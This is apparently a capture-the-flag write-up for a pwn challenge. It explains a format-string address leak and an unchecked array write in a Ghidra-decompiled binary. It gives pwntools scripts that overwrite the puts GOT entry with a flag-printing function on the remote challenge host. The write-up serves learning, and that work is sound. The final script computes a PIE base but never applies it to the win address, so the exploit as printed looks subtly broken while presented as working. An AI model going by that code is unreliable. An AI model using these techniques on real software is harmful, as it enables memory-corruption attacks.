# snow factory

With Christmas on the horizon, can you lend a hand at the snow factory as they get ready to pack presents they GOT for Santa?

```
ncat --ssl snow-factory.julec.tf 1337
```

[⬇️ snow-factory.zip](./snow-factory.zip)

# Writeup

_Did solve this with my collegues as a workshop challenge._

## Analysis

The main function of the Snow Factory binary from Ghidra looks like this:

```c
void win(void) {
  system("/bin/cat flag.txt");
  return;
}

undefined8 main(void) {
  long in_FS_OFFSET;
  int local_64;
  undefined8 local_60;
  char local_58 [72];
  long local_10;

  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  setbuf(stdin,(char *)0x0);
  setbuf(stdout,(char *)0x0);
  puts(&DAT_00102020);
  printf(&DAT_0010205a);
  fgets(local_58,0x40,stdin);
  printf(&DAT_00102074);
  printf(local_58);
  putchar(10);
  printf(&DAT_00102088);
  __isoc99_scanf(&DAT_001020be,&local_64);
  printf(&DAT_001020c8);
  __isoc99_scanf(&DAT_001020fb,&local_60);
  *(undefined8 *)(boxes + (long)local_64 * 8) = local_60;
  puts(&DAT_00102100);
  if (local_10 != *(long *)(in_FS_OFFSET + 0x28)) {
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  return 0;
}
```

After prettifying it in Ghidra we got this (slightly modified for clarity):

```c
void win(void) {
  system("/bin/cat flag.txt");
  return;
}

int main(void) {
  int inBoxNo;
  long inPresentNumber;
  char inName [72];
  setbuf(stdin, 0x0);
  setbuf(stdout, 0x0);
  puts("Welcome message");
  printf("Enter your name: ");
  fgets(inName,0x40,stdin);
  printf("Hello ");
  // printf vulnerability here
  printf(inName);
  putchar("\n");
  printf("What box number to put present in: ");
  __isoc99_scanf("%d",&inBoxNo);
  printf("What present number to put in the box: ");
  __isoc99_scanf("%ld",&inPresentNumber);
  // arbitrary write here, no bounds check
  // boxes[inBoxNo] = inPresentNumber;
  *(long *)(boxes + inBoxNo * 8) = inPresentNumber;
  puts("Thank you for your help!");
  return 0;
}
```

### Three things stand out here:

1. **win function which prints the flag**<br />
   Seems like this is our goal!

2. **printf vulnerability when printing our name**<br />
   The input is stored into `inName` using `fgets` and then printed directly using `printf(inName)`. This means we can use [format specifiers](https://man7.org/linux/man-pages/man3/printf.3.html#DESCRIPTION) to read and write memory.

3. **arbitrary write to the boxes array with no bounds checking**<br />
   We can write any 8 byte value to any index in and outside the `boxes` array. If we can figure out where the `boxes` array is in memory, we can use this to overwrite other data in memory.

## Exploit

### PRINTF - Leaking addresses

Our name is stored on the stack, and when `printf` is called the return address (the next instruction after the call) is pushed onto the stack. The arguments to `printf` are stored in a register spill area adjacent to the stack, but we can walk past it and into the stack using the [format specifier](https://man7.org/linux/man-pages/man3/printf.3.html#DESCRIPTION) `%n$p`, where `n` is the number of argument slots to skip.

Since no real arguments are supplied, it will just keep reading whatever values are next in memory. That gives us plenty of interesting data we can read.

Since this binary is compiled with PIE enabled, the base address will be randomized each time it is run. So we iterate over stack positions until we find a value that looks like a code address. Using information we have from the elf we take that address and subtract the offset of main in the elf and call that `base`.

Then we take `base` modulo `0x1000` (4096) to check if it aligns with a page boundary. If it does we have most likely found the base address of the binary in memory.

```python
from pwn import *
elf = ELF("./snow_factory", checksec=False)
context.binary = elf
context.log_level = "warn"

for i in range(1,100):
    # Start the process
    p = elf.process()

    # Get it to leak the address for the i'th stack value
    p.recvuntil(b"name: ")
    p.sendline(f"%{i}$p".encode())
    p.recvuntil(b"Hello ")
    leak = p.recvuntil(b"\n").decode().strip()

    if leak.startswith("0x"):
        leak = int(leak, 16)
        # Assume base is:
        # candidate base address - the offset of main in the elf
        base = leak-elf.symbols['main']

        # Check if base aligns with page boundary 4096 bytes
        if base % 0x1000 == 0:
            # Most likely found the base address
            print(f"Found base address: {hex(base)} at index {i}")
            break
```

This stopped at index 25: the leaked stack value at that position, minus the static main offset from the ELF, gave us a page-aligned address. So we can assume that this is the base address of the binary in memory for this run.

### Overwriting Global Offset Table entry

The GOT is a section in the ELF binary that contains placeholders for dynamically linked external functions, and it acts like a phone book where the dynamic loader (`ld-linux`) fills in the real addresses when the program starts.

This task hints towards exploiting the GOT with the description "presents they GOT for Santa".

Since we can overwrite arbitrary entries in the `boxes` array we can use this to set the box index to go behind or after the boundaries of the array and into the GOT. Then we can ask it to write the address of another function into the GOT entry of a function the elf will call later.

The only function called after our write is `puts`, so we can overwrite the GOT entry for `puts` with the address of `win`. Then when the elf calls `puts` it will actually call `win` instead.

### Script

```python
from pwn import *

elf = ELF("./snow_factory", checksec=False)
context.binary = elf
context.log_level = "warn"

p = remote("snow-factory.julec.tf", 1337, ssl=True, sni="snow-factory.julec.tf")

# Leak a stack value that resolves to a code address in the binary
p.recvuntil(b"name: ")
p.sendline(b"%25$p")
p.recvuntil(b"Hello ")
leak = int(p.recvuntil(b"\n").decode().strip(), 16)
base = leak - elf.symbols['main'] # Offset of main

# Calculate the offset from boxes to the GOT entry for puts
boxAddress = (elf.got['puts'] - elf.symbols['boxes']) // 8

p.recvuntil(b"in: ")
# Box number to overwrite
# This will now be the GOT entry in the binary for puts
p.sendline(f"{boxAddress}".encode())
p.recvuntil(b"in: ")
# New address for the GOT entry - address of win function
p.sendline(f"{elf.symbols['win']}".encode())
print(p.recvall().decode())
p.close()
```

# Flag

```git
JUL{3xpl01t1ng_th3_sn0w_f4ct0ry_f0r_fun_4nd_fun}
```
